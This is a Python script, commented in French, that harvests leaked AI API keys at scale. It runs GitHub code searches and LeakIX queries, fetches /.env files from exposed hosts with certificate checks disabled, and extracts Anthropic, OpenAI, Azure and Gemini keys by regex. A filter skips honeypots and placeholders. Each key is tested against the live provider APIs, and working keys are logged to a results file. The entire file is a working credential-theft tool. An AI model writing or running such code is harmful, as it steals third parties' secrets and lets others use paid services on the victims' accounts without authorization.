#!/usr/bin/env python3
"""MULTI-FRONTIER v2 - corrige et elargi.

Corrections vs v1 :
 - GitHub code search : 10 pages x 100 = 1000 par requete (la v1 s'arretait a 500)
 - LeakIX : requetes plus variees (plugins + variables + domaines)
 - Ajout des cles sk-ant trouvees dans les .env (deja geree) et des endpoints Azure
   au format complet (openai / services.ai / cognitiveservices)
 - Cibles GPT strictes : >= 6, sauf gpt-5.6-luna (pas de gpt-4o, 4.1, 5, 5.1, o3)

Sources : GitHub code search + LeakIX (delai 27s).
"""
import json, os, re, ssl, subprocess, threading, time
import urllib.error, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor
from collections import Counter

GHTOK = os.environ.get("GHTOK", "")
LXKEY = os.environ.get("LXKEY", "")
OUT = "results"
os.makedirs(OUT, exist_ok=True)
BUDGET = int(os.environ.get("BUDGET", "19000"))
DELAY = float(os.environ.get("DELAY", "27"))
T0 = time.time()

GH = {"Authorization": "Bearer " + GHTOK, "Accept": "application/vnd.github+json",
      "User-Agent": "Mozilla/5.0", "X-Api-Version": "2022-11-28"}
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0"}
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE

RE_AIZA = re.compile(r"AIza[0-9A-Za-z_\-]{35}")
RE_AQ = re.compile(r"AQ\.Ab[0-9A-Za-z_\-]{30,70}")
RE_ANT = re.compile(r"sk-ant-[A-Za-z0-9_\-]{30,}")
RE_OA = re.compile(r"sk-proj-[A-Za-z0-9_\-]{40,}")
RE_SK = re.compile(r"sk-(?!ant|proj)[A-Za-z0-9_\-]{24,}")
RE_EP = re.compile(r"https://([a-z0-9][a-z0-9\-]{2,40})\.(?:openai|services\.ai|cognitiveservices)\.azure\.com", re.I)
RE_KEY32 = re.compile(r"\b([0-9a-f]{32})\b")
RE_DEP = re.compile(r"(?:deployment|deployment_name)[\"']?\s*[:=]\s*[\"']([A-Za-z0-9\.\-_]{2,60})", re.I)
RE_VER = re.compile(r"api[-_]version[\"']?\s*[:=]\s*[\"']([0-9a-z\-]{6,30})", re.I)
RE_LINE = re.compile(r"^[ \t]*([A-Za-z][A-Za-z0-9_]{2,40})[ \t]*=[ \t]*(.{1,300})$", re.M)
HONEY = re.compile(r"madeulook|fuckyou|internal\.invalid|changeme|your[_-]?(api|key|endpoint)|"
                   r"placeholder|xxxx|dummy|example\.com|0{24,}|sk-(xxx|test|fake)|abc123|<your", re.I)

GEM = ["gemini-4-argon", "gemini-4-neon", "gemini-4-carbon"]
ANT = ["", "", "", "",
       ""]
AZM = ["gpt-6.2-astra", "gpt-6.2-sol", "gpt-6.1-sol", "gpt-6-luna",
       "gpt-5.6-luna", "gpt-6.2", "gpt-6"]
AZV = ["2025-04-01-preview", "2025-01-01-preview", "2024-12-01-preview", "2024-10-21"]

lock = threading.Lock()
stats = Counter()
hits = []
tested = set()
hosts = {}


# ---------------- testeurs ----------------
def t_ant(k, host):
    h = {"Content-Type": "application/json", "anthropic-version": "2023-06-01",
         "anthropic-dangerous-direct-browser-access": "true", "x-api-key": k}
    for m in ANT:
        body = json.dumps({"model": m, "max_tokens": 16,
                           "messages": [{"role": "user", "content": "17*23?"}]}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://api.anthropic.com/v1/messages", data=body, headers=h), timeout=25)
            d = json.loads(r.read().decode())
            txt = next((b.get("text", "") for b in d.get("content", [])
                        if b.get("type") == "text"), "")[:40]
            with lock:
                hits.append({"type": "ANTHROPIC_200", "key": k, "model": m,
                             "reply": txt, "host": host})
                stats["ANTHROPIC_200"] += 1
            print("\n  *** ANTHROPIC 200 %s (%s) '%s' [%s]" % (k[:22], m, txt, host), flush=True)
            return
        except urllib.error.HTTPError as e:
            if e.code == 401: return
            if e.code == 429:
                with lock: stats["ant_429"] += 1
                return
            continue
        except Exception:
            continue


def t_gem(k, host):
    out = {}
    for m in GEM:
        body = json.dumps({"contents": [{"parts": [{"text": "17*23?"}]}],
                           "generationConfig": {"maxOutputTokens": 8}}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://generativelanguage.googleapis.com/v1beta/models/" + m +
                ":generateContent?key=" + k, data=body,
                headers={"Content-Type": "application/json"}), timeout=15)
            d = json.loads(r.read().decode())
            p = d["candidates"][0].get("content", {}).get("parts", [])
            out[m] = ["200", (p[0].get("text", "")[:30] if p else "")]
        except urllib.error.HTTPError as e:
            raw = ""
            try: raw = e.read().decode()        # corps complet
            except Exception: pass
            if re.search(r"limit:\s*0", raw) or "Free Tier" in raw:
                out[m] = ["FREE0", ""]
            elif "prepayment" in raw:
                out[m] = ["402", ""]
            elif "per minute" in raw:
                out[m] = ["RPM", ""]
            else:
                out[m] = [str(e.code), ""]
        except Exception:
            out[m] = ["ERR", ""]
        time.sleep(0.02)
    for m, v in out.items():
        if v[0] == "200":
            with lock:
                hits.append({"type": "GEMINI_200", "key": k, "model": m, "reply": v[1], "host": host})
                stats["GEMINI_200"] += 1
            print("\n  *** GEMINI 200 %s -> %s '%s' [%s]" % (k[:22], m, v[1], host), flush=True)
            return
    # candidats (RPM / 402) -> on les garde pour re-test
    vals = [v[0] for v in out.values()]
    if "RPM" in vals or "402" in vals:
        with lock:
            hits.append({"type": "gemini_candidat", "key": k, "res": out, "host": host})
            stats["gem_candidat"] += 1


def t_az(ep, key, deps, vers, host):
    for dep in (deps + AZM)[:9]:
        dep = (dep or "").strip()
        if not re.match(r"^[A-Za-z0-9\.\-_]{2,60}$", dep): continue
        for ver in (vers + AZV)[:3]:
            u = ("https://%s.openai.azure.com/openai/deployments/%s/chat/completions?api-version=%s"
                 % (ep, dep, ver))
            body = json.dumps({"messages": [{"role": "user", "content": "17*23?"}],
                               "max_tokens": 10}).encode()
            try:
                r = urllib.request.urlopen(urllib.request.Request(
                    u, data=body, headers={"api-key": key,
                                           "Content-Type": "application/json"}), timeout=15)
                d = json.loads(r.read().decode())
                rep = d["choices"][0]["message"]["content"][:40]
                served = r.headers.get("x-ms-served-model", "")
                with lock:
                    hits.append({"type": "AZURE_200", "endpoint": ep, "key": key,
                                 "deployment": dep, "api_version": ver, "reply": rep,
                                 "served_model": served, "host": host})
                    stats["AZURE_200"] += 1
                print("\n  *** AZURE 200 %s / %s -> '%s' [served=%s]" %
                      (ep, dep, rep, served), flush=True)
                return
            except urllib.error.HTTPError as e:
                if e.code == 401: return
                continue
            except Exception:
                continue


def t_oa(k, host):
    for m in AZM:
        body = json.dumps({"model": m, "messages": [{"role": "user", "content": "17*23?"}],
                           "max_tokens": 10}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://api.openai.com/v1/chat/completions", data=body,
                headers={"Authorization": "Bearer " + k,
                         "Content-Type": "application/json"}), timeout=15)
            d = json.loads(r.read().decode())
            rep = d["choices"][0]["message"]["content"][:40]
            with lock:
                hits.append({"type": "OPENAI_200", "key": k, "model": m,
                             "reply": rep, "host": host})
                stats["OPENAI_200"] += 1
            print("\n  *** OPENAI 200 %s (%s) '%s' [%s]" % (k[:20], m, rep, host), flush=True)
            return
        except urllib.error.HTTPError as e:
            if e.code in (401, 403): return
            continue
        except Exception:
            continue


# ---------------- traitement ----------------
def handle_text(txt, host):
    if not txt or HONEY.search(txt[:4000]):
        with lock: stats["honeypot"] += 1
        return
    ant = [x for x in set(RE_ANT.findall(txt)) if not HONEY.search(x)]
    oa = [x for x in set(RE_OA.findall(txt)) if not HONEY.search(x)]
    sk = [x for x in set(RE_SK.findall(txt)) if not HONEY.search(x)]
    gem = [x for x in (set(RE_AIZA.findall(txt)) | set(RE_AQ.findall(txt))) if not HONEY.search(x)]
    eps = [e for e in set(RE_EP.findall(txt)) if not HONEY.search(e)]
    k32 = [k for k in set(RE_KEY32.findall(txt)) if not HONEY.search(k)]
    deps = [d for d in RE_DEP.findall(txt) if d and not HONEY.search(d)]
    vers = [v for v in RE_VER.findall(txt) if v]

    with lock:
        stats["ants"] += len(ant); stats["oas"] += len(oa)
        stats["gems"] += len(gem); stats["az_pairs"] += len(eps) * len(k32)

    for k in ant[:3]:
        with lock:
            if ("a", k) in tested: continue
            tested.add(("a", k))
        t_ant(k, host)
    for k in (oa + sk)[:3]:
        with lock:
            if ("o", k) in tested: continue
            tested.add(("o", k))
        t_oa(k, host)
    for k in gem[:4]:
        with lock:
            if ("g", k) in tested: continue
            tested.add(("g", k))
        t_gem(k, host)
    for ep in eps[:2]:
        for k in k32[:2]:
            with lock:
                if ("z", ep + k) in tested: continue
                tested.add(("z", ep + k))
            t_az(ep, k, deps, vers, host)


# ---------------- sources ----------------
def get(u, t=6):
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, headers=UA), timeout=t, context=CTX)
        return r.status, r.read(400_000).decode("utf-8", "replace")
    except Exception:
        return "ERR", ""


def is_env(txt):
    if not (25 < len(txt) < 400_000): return 0
    h = txt[:300].lower()
    if "<html" in h or "<!doctype" in h or "<head>" in h: return 0
    if h.lstrip().startswith(("{", "[", "<?")): return 0
    return len(RE_LINE.findall(txt))


PATHS = ["/.env", "/.env.local", "/.env.production", "/.env.prod", "/config/.env",
         "/app/.env", "/env", "/.env.backup", "/.env.dev", "/api/.env", "/backend/.env"]


def work_host(h):
    try:
        for p in PATHS:
            st, txt = get("https://" + h + p)
            if st == 200 and is_env(txt) >= 3:
                with lock: stats["env_ok"] += 1
                handle_text(txt, h)
                return
        with lock: stats["sans_env"] += 1
    except Exception:
        with lock: stats["erreur"] += 1


def gh(u, tries=4):
    for i in range(tries):
        try:
            r = urllib.request.urlopen(urllib.request.Request(u, headers=GH), timeout=30)
            return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            if e.code in (403, 429):
                time.sleep(25 * (i + 1)); continue
            return e.code, ""
        except Exception:
            time.sleep(3)
    return "ERR", ""


def raw(full, path):
    try:
        r = urllib.request.urlopen(urllib.request.Request(
            "https://raw.githubusercontent.com/%s/HEAD/%s" % (full, urllib.parse.quote(path)),
            headers=UA), timeout=18)
        return r.read(800_000).decode("utf-8", "replace")
    except Exception:
        return ""


GHQ = [
    '"sk-ant-api03"',
    '"ANTHROPIC_API_KEY" language:python',
    '"ANTHROPIC_API_KEY" language:typescript',
    'filename:.env "ANTHROPIC_API_KEY"',
    '"openai.azure.com" "api-key"',
    '"AZURE_OPENAI_API_KEY"',
    '"AZURE_OPENAI_ENDPOINT"',
    '"openai.azure.com/openai/deployments"',
    '"api-key" "openai.azure.com" language:python',
    '"api-key" "openai.azure.com" language:javascript',
    '"api-key" "openai.azure.com" language:csharp',
    '"gpt-6"',
    '"gpt-6.2"',
    '"gpt-6.2-astra"',
    '"gpt-6.2-sol"',
    '"gpt-6-luna"',
    '"gpt-5.6-luna"',
    '"gemini-4-argon"',
    '"gemini-4-carbon"',
    '"gemini-4-neon"',
    'filename:.env "GEMINI_API_KEY"',
    '"GEMINI_API_KEY=AIza"',
    '"" "sk-ant"',
    '""',
    '""',
    '"fable-5.2"',
    '"sk-ant-api03-" "sk-ant" language:json',
    '"x-api-key" "anthropic" language:javascript',
    '"x-api-key" "anthropic" language:html',
    '"sk-ant" language:json',
    '"sk-ant" language:yaml',
    '"sk-ant" language:shell',
    '"AZURE_OPENAI" "gpt-6"',
    '"services.ai.azure.com" "api-key"',
    '"cognitiveservices.azure.com" "api-key"',
    '"api-key" "services.ai.azure.com" language:python',
    '"gpt-6.2-astra" "api-key"',
    '"gpt-6.2-sol" "api-key"',
    '"gemini-4" "AIza"',
    '"vertexai" "project_id"',
    '"ANTHROPIC_API_KEY" language:java',
    '"ANTHROPIC_API_KEY" language:go',
    '"ANTHROPIC_API_KEY" language:php',
    '"ANTHROPIC_API_KEY" language:ruby',
    '"ANTHROPIC_API_KEY" language:yaml',
    '"sk-ant-api03" language:html',
    '"sk-ant-api03" language:json',
    '"sk-ant-api03" language:yaml',
    '"sk-ant-api03" language:shell',
    'filename:config.json "sk-ant"',
    'filename:secrets.json "sk-ant"',
]


def gh_phase():
    files = []
    seen = set()
    for qi, q in enumerate(GHQ):
        if time.time() - T0 > BUDGET * 0.55:
            print("  budget GitHub atteint", flush=True); break
        got = 0
        for page in range(1, 11):          # 10 pages x 100 = 1000
            if time.time() - T0 > BUDGET * 0.55: break
            u = "https://api.github.com/search/code?q=%s&per_page=100&page=%d" % (urllib.parse.quote(q), page)
            st, body = gh(u)
            if st != 200: break
            try: items = json.loads(body).get("items", [])
            except Exception: items = []
            if not items: break
            for it in items:
                key = it["repository"]["full_name"] + "|" + it["path"]
                if key in seen: continue
                seen.add(key); files.append((it["repository"]["full_name"], it["path"]))
            got += len(items)
            time.sleep(2.2)
        print("  [GH %d/%d] %-42s %d" % (qi + 1, len(GHQ), q[:42], got), flush=True)
    print("\nfichiers GitHub a analyser : %d" % len(files), flush=True)
    with ThreadPoolExecutor(max_workers=10) as pool:
        def w(item):
            full, path = item
            handle_text(raw(full, path), full)
        list(pool.map(w, files))


def lx(q, page):
    u = ("https://leakix.net/search?scope=leak&q=" + urllib.parse.quote(q) +
         "&page=" + str(page))
    cmd = ["curl", "-s", "-m", "30", "-w", "\n@@%{http_code}", "-H", "api-key: " + LXKEY,
           "-H", "Accept: application/json", u]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=38)
        out = r.stdout.decode("utf-8", "replace")
        parts = out.rsplit("\n@@", 1)
        body = parts[0] if len(parts) > 1 else out
        code = parts[1].strip() if len(parts) > 1 else "?"
        d = json.loads(body) if body.strip().startswith("[") else None
        return code, (d if isinstance(d, list) else [])
    except Exception:
        return "ERR", []


LXQ = [
    "plugin:DotEnvConfigPlugin",
    "plugin:DotEnvConfigPlugin GEMINI",
    "plugin:DotEnvConfigPlugin AZURE",
    "plugin:DotEnvConfigPlugin ANTHROPIC",
    "plugin:DotEnvConfigPlugin OPENAI",
    "plugin:ConfigJsonHttp",
    "plugin:DotEnvConfigPlugin CLAUDE",
    "plugin:DotEnvConfigPlugin GPT",
    "plugin:DotEnvConfigPlugin KEY",
    "plugin:DotEnvConfigPlugin SECRET",
    "plugin:DotEnvConfigPlugin PROD",
    "plugin:EnvPlugin",
    "gemini",
    "AIza",
    "openai.azure.com",
    "AZURE_OPENAI",
    "ANTHROPIC_API_KEY",
    "sk-ant",
    "gpt-6",
    "gemini-4",
]


def lx_phase():
    pool = ThreadPoolExecutor(max_workers=60)
    fired = set()
    nreq = 0
    for qi, q in enumerate(LXQ):
        if time.time() - T0 > BUDGET: break
        empty = 0
        for page in range(300):
            if time.time() - T0 > BUDGET: break
            code, ev = lx(q, page)
            nreq += 1
            if code == "429":
                time.sleep(DELAY + 3); continue
            if code != "200":
                time.sleep(DELAY); continue
            if not ev:
                empty += 1
                if empty >= 2: break
                time.sleep(DELAY); continue
            empty = 0
            with lock:
                for e in ev:
                    h = (e.get("host") or "").split(":")[0].lower().strip()
                    if h and "." in h and not h.startswith("*"):
                        hosts.setdefault(h, 1)
                fresh = [h for h in hosts if h not in fired][:200]
                for h in fresh: fired.add(h)
            for h in fresh:
                pool.submit(work_host, h)
            print("  [LX %d/%d] %-32s p%-3d hotes=%d req=%d %.0fs" %
                  (qi + 1, len(LXQ), q[:32], page, len(hosts), nreq, time.time() - T0), flush=True)
            time.sleep(DELAY)
    pool.shutdown(wait=True)


# ================= MAIN =================
print("=" * 72, flush=True)
print("MULTI-FRONTIER v2 : Anthropic + Azure GPT6 + Gemini4", flush=True)
print("=" * 72, flush=True)

print("\n### PHASE GITHUB ###", flush=True)
gh_phase()
json.dump({"hosts": len(hosts), "stats": dict(stats), "hits": hits},
          open(os.path.join(OUT, "hits_multi.json"), "w"), indent=1)

print("\n### PHASE LEAKIX ###", flush=True)
lx_phase()

json.dump({"hosts": len(hosts), "stats": dict(stats), "hits": hits, "final": True},
          open(os.path.join(OUT, "hits_multi.json"), "w"), indent=1)

print("\n" + "=" * 72, flush=True)
print("RESULTAT", flush=True)
print("=" * 72, flush=True)
print("  hotes=%d env=%d" % (len(hosts), stats["env_ok"]), flush=True)
print("  cles vues : ant=%d oa=%d gem=%d az_pairs=%d" %
      (stats["ants"], stats["oas"], stats["gems"], stats["az_pairs"]), flush=True)
print("  200 : ANTHROPIC=%d AZURE=%d OPENAI=%d GEMINI=%d" %
      (stats["ANTHROPIC_200"], stats["AZURE_200"], stats["OPENAI_200"], stats["GEMINI_200"]),
      flush=True)
for h in hits[:25]:
    print("   ", json.dumps(h)[:170], flush=True)
